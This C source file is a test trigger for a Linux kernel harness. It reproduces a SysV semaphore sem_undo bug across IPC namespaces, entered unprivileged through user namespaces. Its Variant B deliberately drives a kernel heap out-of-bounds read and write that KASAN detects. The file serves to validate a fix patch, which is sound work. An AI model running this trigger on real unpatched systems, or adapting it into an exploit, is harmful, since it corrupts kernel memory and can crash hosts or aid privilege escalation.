// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 Vaibhav (kproof)
// Guest trigger for the SysV IPC sem_undo namespace harness
// (findings7/ipc-hunt.md F1, findings7/fix-ipc-patch.md SS4,
// findings7/fix-ipc-harness.md; fix patches/ipc-sem-undo-ns-fix.patch).
//
// sem_undo entries are per task but were keyed by semid alone, with no
// ipc_namespace recorded (ipc/sem.c struct sem_undo). After
// unshare(CLONE_NEWIPC) the same task therefore reuses its old-namespace
// undo for the new namespace's set when the semids collide -- and the
// first set created in any fresh namespace gets semid 0 (ipc/util.c:
// ipc_init_ids seq=0/last_idx=-1, idr idx 0), so the collision is
// deterministic: a == 0 and b == a, asserted below. A mismatch is
// INCONCLUSIVE (something else created a semaphore first) and exits
// non-zero with a distinct marker; the host checker fails BOTH legs on
// it, never an auto-pass.
//
// Two independent actor phases run sequentially in this one helper
// (fresh pipes + fresh actor child per phase; the main process never
// creates a semaphore set itself):
//
//   Variant A (semantic oracle, no sanitizer needed): namespace A,
//   semget(250) -> semid 0, SETVAL sem0=0, semop(+1, SEM_UNDO) so
//   A sem0=1 with adj[0]=-1. unshare to empty namespace B,
//   semget(250) -> semid 0, SETVAL sem0=5. Actor _exit(0) runs
//   exit_sem() with nsproxy=B.
//     correct kernel:  A sem0=0 (undo applied in A), B sem0=5
//     baseline kernel: A sem0=1 (never undone), B sem0=4 (A adj in B)
//   Holder (stays in A) and observer (in B) report GETVAL after the
//   actor is reaped; the canonical line is
//     IPC-VARIANT-A: A=<v> B=<v> SEMID_A=<a> SEMID_B=<b>
//
//   Variant B (KASAN oracle): namespace A2 with nsems=1 (undo is one
//   short), semop(+1, SEM_UNDO); namespace B2 with nsems=250,
//   SETVAL sem249=1, semop(249, -1, SEM_UNDO|IPC_NOWAIT). Baseline:
//   find_alloc_undo(B2, 0) returns the size-1 A2 undo and
//   perform_atomic_semop reads/writes adj[249] far past the allocation
//   (KASAN heap redzone report), exit_sem then reads adj[1..249] out
//   of bounds too. Patched: a fresh 250-slot undo is allocated for B2,
//   the op returns 0, and at exit A2 sem0 goes 1->0 while B2 sem249
//   goes 0->1. Canonical line:
//     IPC-VARIANT-B: A=<v> B249=<v> B_SEMOP_RC=<rc> ...
//   Variant B runs ONLY after Variant A has fully reported (all
//   Variant A markers are already on the serial console), and uses a
//   separate actor with its own sem_undo_list, so baseline Variant B
//   corruption (a recoverable KASAN report, or at worst a later panic
//   in the corrupted exit path) cannot destroy the Variant A verdict.
//
// Actor tree: the actor child unshares CLONE_NEWUSER and signals the
// main process (still in the initial namespace), which writes
// setgroups=deny + uid_map/gid_map for it (report SS4 pattern), then
// the actor unshares CLONE_NEWIPC. Every process keeps the pipe fds
// created by main before the fork across unshare(). Main reaps the
// actor before signalling holder/observer to report GETVALs.
//
// Exit status: 0 iff both phases ran end to end (setup + collision +
// reporting complete; the VALUES are not judged here -- baseline {1,4}
// also exits 0, the host checker is the discriminator). 2 on the
// semid-mismatch INCONCLUSIVE marker, 1 on other setup failures.
// The guest driver prints its done marker only on rc 0.
//
// NOTE: never print the kernel KASAN header text in this file's log
// lines (checker anchors on it); the "B-SEMOP" wording below is chosen
// so no helper line can false-match the kernel report pattern.

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ipc.h>
#include <sys/sem.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

/* glibc's <sys/sem.h> deliberately does not define union semun. */
union semun {
	int val;
	struct semid_ds *buf;
	unsigned short *array;
	struct seminfo *__buf;
};

#define PHASE_A_NSEMS 250
#define PHASE_B_A_NSEMS 1
#define PHASE_B_NSEMS 250
#define PHASE_B_INDEX 249

struct phase_pipes {
	int map_ready[2];
	int map_go[2];
	int a_to_main[2];
	int a_to_holder[2];
	int b_to_main[2];
	int b_to_obsv[2];
	int holder_go[2];
	int holder_val[2];
	int obsv_go[2];
	int obsv_val[2];
	int bsemop[2];	/* variant B only: actor -> main (rc, errno) */
};

struct phase_cfg {
	int is_b;		/* 0 = variant A, 1 = variant B */
	int nsems_a;
	int obsv_index;		/* sem_num the observer reads in B */
};

static int write_full(int fd, const void *buf, size_t len)
{
	const char *p = buf;

	while (len > 0) {
		ssize_t n = write(fd, p, len);

		if (n < 0) {
			if (errno == EINTR)
				continue;
			return -1;
		}
		if (n == 0)
			return -1;
		p += n;
		len -= (size_t)n;
	}
	return 0;
}

static int read_full(int fd, void *buf, size_t len)
{
	char *p = buf;

	while (len > 0) {
		ssize_t n = read(fd, p, len);

		if (n < 0) {
			if (errno == EINTR)
				continue;
			return -1;
		}
		if (n == 0)
			return -1;	/* EOF: peer died */
		p += n;
		len -= (size_t)n;
	}
	return 0;
}

static int write_int(int fd, int v)
{
	return write_full(fd, &v, sizeof(v));
}

static int read_int(int fd, int *v)
{
	return read_full(fd, v, sizeof(*v));
}

/* Close every pipe fd except the keep[] list. Called once per role,
 * before any open() that could reuse a closed number, so a stray
 * double close in a later role cannot happen. */
static void close_unneeded(struct phase_pipes *pp, const int *keep, int nkeep)
{
	int *fds[22];
	int i, j;

	fds[0] = &pp->map_ready[0];  fds[1] = &pp->map_ready[1];
	fds[2] = &pp->map_go[0];     fds[3] = &pp->map_go[1];
	fds[4] = &pp->a_to_main[0];  fds[5] = &pp->a_to_main[1];
	fds[6] = &pp->a_to_holder[0]; fds[7] = &pp->a_to_holder[1];
	fds[8] = &pp->b_to_main[0];  fds[9] = &pp->b_to_main[1];
	fds[10] = &pp->b_to_obsv[0]; fds[11] = &pp->b_to_obsv[1];
	fds[12] = &pp->holder_go[0]; fds[13] = &pp->holder_go[1];
	fds[14] = &pp->holder_val[0]; fds[15] = &pp->holder_val[1];
	fds[16] = &pp->obsv_go[0];   fds[17] = &pp->obsv_go[1];
	fds[18] = &pp->obsv_val[0];  fds[19] = &pp->obsv_val[1];
	fds[20] = &pp->bsemop[0];    fds[21] = &pp->bsemop[1];

	for (i = 0; i < 22; i++) {
		int fd = *fds[i];
		int keepfd = 0;

		if (fd < 0)
			continue;
		for (j = 0; j < nkeep; j++) {
			if (fd == keep[j])
				keepfd = 1;
		}
		if (!keepfd) {
			close(fd);
			*fds[i] = -1;
		}
	}
}

static int sem_setval(int semid, int num, int val)
{
	union semun arg;

	arg.val = val;
	return semctl(semid, num, SETVAL, arg);
}

static void setup_fail_actor(const char *what)
{
	printf("IPC-SETUP-FAIL: actor %s errno=%d\n", what, errno);
	fflush(stdout);
	_exit(3);
}

/* Holder: stays in namespace A; reports GETVAL(sem 0) once main
 * signals (after the actor has been reaped). Never returns. */
static void holder_main(struct phase_pipes *pp)
{
	int keep[] = { pp->a_to_holder[0], pp->holder_go[0], pp->holder_val[1] };
	int a = -1, v, go;

	close_unneeded(pp, keep, 3);
	if (read_int(pp->a_to_holder[0], &a) < 0)
		_exit(4);
	if (read_full(pp->holder_go[0], &go, 1) < 0)
		_exit(4);
	v = semctl(a, 0, GETVAL);
	printf("IPC-TRIGGER: HOLDER GETVAL_A=%d semid=%d\n", v, a);
	fflush(stdout);
	write_int(pp->holder_val[1], v);
	_exit(0);
}

/* Observer: in namespace B; reports GETVAL(obsv_index) once main
 * signals (variant A: sem 0; variant B: sem 249). Never returns. */
static void observer_main(struct phase_pipes *pp, const struct phase_cfg *cfg)
{
	int keep[] = { pp->b_to_obsv[0], pp->obsv_go[0], pp->obsv_val[1] };
	int b = -1, v, go;

	close_unneeded(pp, keep, 3);
	if (read_int(pp->b_to_obsv[0], &b) < 0)
		_exit(4);
	if (read_full(pp->obsv_go[0], &go, 1) < 0)
		_exit(4);
	v = semctl(b, cfg->obsv_index, GETVAL);
	printf("IPC-TRIGGER: OBSERVER GETVAL_B=%d semid=%d sem_num=%d\n",
	       v, b, cfg->obsv_index);
	fflush(stdout);
	write_int(pp->obsv_val[1], v);
	_exit(0);
}

/* Actor: userns handshake, namespace A work, unshare to B, namespace
 * B work, _exit(0) (exit_sem runs in B -- the cross-namespace apply
 * under test). Never returns. */
static void actor_main(struct phase_pipes *pp, const struct phase_cfg *cfg)
{
	int keep[] = {
		pp->map_ready[1], pp->map_go[0],
		pp->a_to_holder[0], pp->a_to_holder[1], pp->a_to_main[1],
		pp->b_to_obsv[0], pp->b_to_obsv[1], pp->b_to_main[1], pp->bsemop[1],
	};
	struct sembuf sop;
	pid_t pid;
	char c;
	int a, b, rc;

	close_unneeded(pp, keep, 9);

	if (unshare(CLONE_NEWUSER) < 0)
		setup_fail_actor("unshare(CLONE_NEWUSER)");
	c = 'R';
	if (write_full(pp->map_ready[1], &c, 1) < 0)
		setup_fail_actor("write map_ready");
	if (read_full(pp->map_go[0], &c, 1) < 0)
		setup_fail_actor("read map_go");
	printf("IPC-TRIGGER: actor pid=%d userns maps done uid=%d\n",
	       (int)getpid(), (int)getuid());
	fflush(stdout);

	if (unshare(CLONE_NEWIPC) < 0)
		setup_fail_actor("unshare(CLONE_NEWIPC) to A");

	pid = fork();
	if (pid < 0)
		setup_fail_actor("fork holder");
	if (pid == 0)
		holder_main(pp);

	a = semget(IPC_PRIVATE, cfg->nsems_a, IPC_CREAT | 0600);
	if (a < 0)
		setup_fail_actor("semget A");
	if (sem_setval(a, 0, 0) < 0)
		setup_fail_actor("semctl A SETVAL 0");
	sop.sem_num = 0;
	sop.sem_op = +1;
	sop.sem_flg = SEM_UNDO;
	if (semop(a, &sop, 1) < 0)
		setup_fail_actor("semop A +1 SEM_UNDO");
	printf("IPC-TRIGGER: %s actor A semid=%d nsems=%d (sem0=1, adj0=-1)\n",
	       cfg->is_b ? "VARIANT-B" : "VARIANT-A", a, cfg->nsems_a);
	fflush(stdout);
	if (write_int(pp->a_to_holder[1], a) < 0 ||
	    write_int(pp->a_to_main[1], a) < 0)
		setup_fail_actor("write A semid");

	if (unshare(CLONE_NEWIPC) < 0)
		setup_fail_actor("unshare(CLONE_NEWIPC) to B");

	pid = fork();
	if (pid < 0)
		setup_fail_actor("fork observer");
	if (pid == 0)
		observer_main(pp, cfg);

	b = semget(IPC_PRIVATE, PHASE_B_NSEMS, IPC_CREAT | 0600);
	if (b < 0)
		setup_fail_actor("semget B");
	if (write_int(pp->b_to_obsv[1], b) < 0 ||
	    write_int(pp->b_to_main[1], b) < 0)
		setup_fail_actor("write B semid");
	printf("IPC-TRIGGER: %s actor B semid=%d nsems=%d\n",
	       cfg->is_b ? "VARIANT-B" : "VARIANT-A", b, PHASE_B_NSEMS);
	fflush(stdout);

	if (cfg->is_b) {
		/* Variant B: the cross-namespace out-of-bounds op. On the
		 * patched kernel a fresh 250-slot undo is allocated and
		 * this returns 0; on baseline it touches the size-1 A
		 * undo at index 249 (kernel sanitizer report) and may
		 * return -ERANGE from the garbage read. */
		int err = 0;

		if (sem_setval(b, PHASE_B_INDEX, 1) < 0)
			setup_fail_actor("semctl B SETVAL 249");
		sop.sem_num = PHASE_B_INDEX;
		sop.sem_op = -1;
		sop.sem_flg = SEM_UNDO | IPC_NOWAIT;
		rc = semop(b, &sop, 1);
		if (rc < 0)
			err = errno;
		printf("IPC-TRIGGER: B-SEMOP semid=%d rc=%d errno=%d\n",
		       b, rc, err);
		fflush(stdout);
		write_int(pp->bsemop[1], rc);
		write_int(pp->bsemop[1], err);
	} else {
		/* Variant A: B sem0 = 5 (SETVAL does not touch semadj). */
		if (sem_setval(b, 0, 5) < 0)
			setup_fail_actor("semctl B SETVAL 5");
		printf("IPC-TRIGGER: VARIANT-A actor B sem0 set to 5, exiting\n");
		fflush(stdout);
	}
	fflush(stdout);
	_exit(0);
}

static int write_map_file(pid_t pid, const char *name, const char *content)
{
	char path[64];
	int fd, rc;

	snprintf(path, sizeof(path), "/proc/%d/%s", (int)pid, name);
	fd = open(path, O_WRONLY);
	if (fd < 0)
		return -1;
	rc = write_full(fd, content, strlen(content));
	if (close(fd) < 0)
		rc = -1;
	return rc;
}

/* Run one phase. Returns 0 = sequence completed and reported (values
 * NOT judged), 2 = semid-collision INCONCLUSIVE, 1 = setup failure. */
static int run_phase(const struct phase_cfg *cfg)
{
	struct phase_pipes pp;
	int keep_main[9];
	pid_t actor;
	int status = 0, a = -1, b = -1, aval = -999, bval = -999;
	int bsemop_rc = -999, bsemop_errno = -999;
	char c, buf_uid[32], buf_gid[32];
	int phase_rc;

	memset(&pp, -1, sizeof(pp));
	if (pipe(pp.map_ready) < 0 || pipe(pp.map_go) < 0 ||
	    pipe(pp.a_to_main) < 0 || pipe(pp.a_to_holder) < 0 ||
	    pipe(pp.b_to_main) < 0 || pipe(pp.b_to_obsv) < 0 ||
	    pipe(pp.holder_go) < 0 || pipe(pp.holder_val) < 0 ||
	    pipe(pp.obsv_go) < 0 || pipe(pp.obsv_val) < 0 ||
	    pipe(pp.bsemop) < 0) {
		printf("IPC-SETUP-FAIL: pipe() errno=%d\n", errno);
		fflush(stdout);
		return 1;
	}
	/* Main's keep list: the ends main itself reads/writes. */
	keep_main[0] = pp.map_ready[0]; keep_main[1] = pp.map_go[1];
	keep_main[2] = pp.a_to_main[0]; keep_main[3] = pp.b_to_main[0];
	keep_main[4] = pp.holder_go[1]; keep_main[5] = pp.holder_val[0];
	keep_main[6] = pp.obsv_go[1];   keep_main[7] = pp.obsv_val[0];
	keep_main[8] = pp.bsemop[0];

	printf("IPC-TRIGGER: %s phase begin (nsems_a=%d obsv_index=%d)\n",
	       cfg->is_b ? "VARIANT-B" : "VARIANT-A",
	       cfg->nsems_a, cfg->obsv_index);
	fflush(stdout);

	actor = fork();
	if (actor < 0) {
		printf("IPC-SETUP-FAIL: fork actor errno=%d\n", errno);
		fflush(stdout);
		return 1;
	}
	if (actor == 0)
		actor_main(&pp, cfg);

	close_unneeded(&pp, keep_main, 9);
	phase_rc = 0;

	/* Userns handshake: actor signals, main writes its maps. */
	if (read_full(pp.map_ready[0], &c, 1) < 0) {
		printf("IPC-SETUP-FAIL: no map_ready from actor (died early?)\n");
		fflush(stdout);
		phase_rc = 1;
		goto reap;
	}
	snprintf(buf_uid, sizeof(buf_uid), "0 %d 1\n", (int)getuid());
	snprintf(buf_gid, sizeof(buf_gid), "0 %d 1\n", (int)getgid());
	if (write_map_file(actor, "setgroups", "deny\n") < 0 ||
	    write_map_file(actor, "uid_map", buf_uid) < 0 ||
	    write_map_file(actor, "gid_map", buf_gid) < 0) {
		printf("IPC-SETUP-FAIL: writing userns maps for actor %d errno=%d (continuing; actor may still run unmapped)\n",
		       (int)actor, errno);
		fflush(stdout);
	}
	c = 'G';
	if (write_full(pp.map_go[1], &c, 1) < 0) {
		printf("IPC-SETUP-FAIL: write map_go errno=%d\n", errno);
		fflush(stdout);
		phase_rc = 1;
		goto reap;
	}

	if (read_int(pp.a_to_main[0], &a) < 0 ||
	    read_int(pp.b_to_main[0], &b) < 0) {
		printf("IPC-SETUP-FAIL: actor died before reporting semids a=%d b=%d\n",
		       a, b);
		fflush(stdout);
		phase_rc = 1;
		goto reap;
	}
	if (cfg->is_b &&
	    (read_int(pp.bsemop[0], &bsemop_rc) < 0 ||
	     read_int(pp.bsemop[0], &bsemop_errno) < 0)) {
		printf("IPC-SETUP-FAIL: actor died before B-SEMOP report\n");
		fflush(stdout);
		phase_rc = 1;
		goto reap;
	}

reap:
	if (waitpid(actor, &status, 0) < 0)
		status = -1;
	printf("IPC-TRIGGER: %s actor exited status=0x%x\n",
	       cfg->is_b ? "VARIANT-B" : "VARIANT-A", status);
	fflush(stdout);
	if (phase_rc != 0)
		return phase_rc;

	if (a != b || a < 0) {
		printf("IPC-TRIGGER: INCONCLUSIVE semid mismatch variant=%s a=%d b=%d (expected a=0 b=0; something else created a semaphore in a fresh namespace)\n",
		       cfg->is_b ? "B" : "A", a, b);
		fflush(stdout);
		/* Kill nothing: holder/observer may still be blocked on
		 * their go pipes in orphaned namespaces; signal them so
		 * they report and exit instead of leaking. */
		c = 'D';
		write_full(pp.holder_go[1], &c, 1);
		write_full(pp.obsv_go[1], &c, 1);
		read_int(pp.holder_val[0], &aval);
		read_int(pp.obsv_val[0], &bval);
		return 2;
	}

	/* Actor reaped: exit_sem has run. Now let holder/observer read. */
	c = 'D';
	if (write_full(pp.holder_go[1], &c, 1) < 0 ||
	    write_full(pp.obsv_go[1], &c, 1) < 0 ||
	    read_int(pp.holder_val[0], &aval) < 0 ||
	    read_int(pp.obsv_val[0], &bval) < 0) {
		printf("IPC-SETUP-FAIL: holder/observer died before reporting\n");
		fflush(stdout);
		return 1;
	}

	if (cfg->is_b) {
		printf("IPC-VARIANT-B: A=%d B249=%d B_SEMOP_RC=%d B_SEMOP_ERRNO=%d SEMID_A=%d SEMID_B=%d\n",
		       aval, bval, bsemop_rc, bsemop_errno, a, b);
	} else {
		printf("IPC-VARIANT-A: A=%d B=%d SEMID_A=%d SEMID_B=%d\n",
		       aval, bval, a, b);
	}
	fflush(stdout);
	return 0;
}

int main(void)
{
	struct phase_cfg cfga = { 0, PHASE_A_NSEMS, 0 };
	struct phase_cfg cfgb = { 1, PHASE_B_A_NSEMS, PHASE_B_INDEX };
	int rc;

	signal(SIGPIPE, SIG_IGN);

	printf("IPC-TRIGGER: BEGIN sem_undo namespace sequence "
	       "(variant A semantic, then variant B sanitizer)\n");
	fflush(stdout);

	rc = run_phase(&cfga);
	if (rc != 0) {
		printf("IPC-TRIGGER: ABORT after variant A rc=%d (variant B skipped)\n", rc);
		fflush(stdout);
		return rc;
	}

	/* Variant B only after every Variant A marker above is flushed:
	 * the two phases use separate actors/namespaces, and the host
	 * checker gates the baseline leg on Variant A alone, so any
	 * baseline Variant B fallout cannot mask the Variant A verdict. */
	rc = run_phase(&cfgb);
	if (rc != 0) {
		printf("IPC-TRIGGER: ABORT after variant B rc=%d\n", rc);
		fflush(stdout);
		return rc;
	}

	printf("IPC-TRIGGER: SEQUENCE-COMPLETE\n");
	fflush(stdout);
	return 0;
}
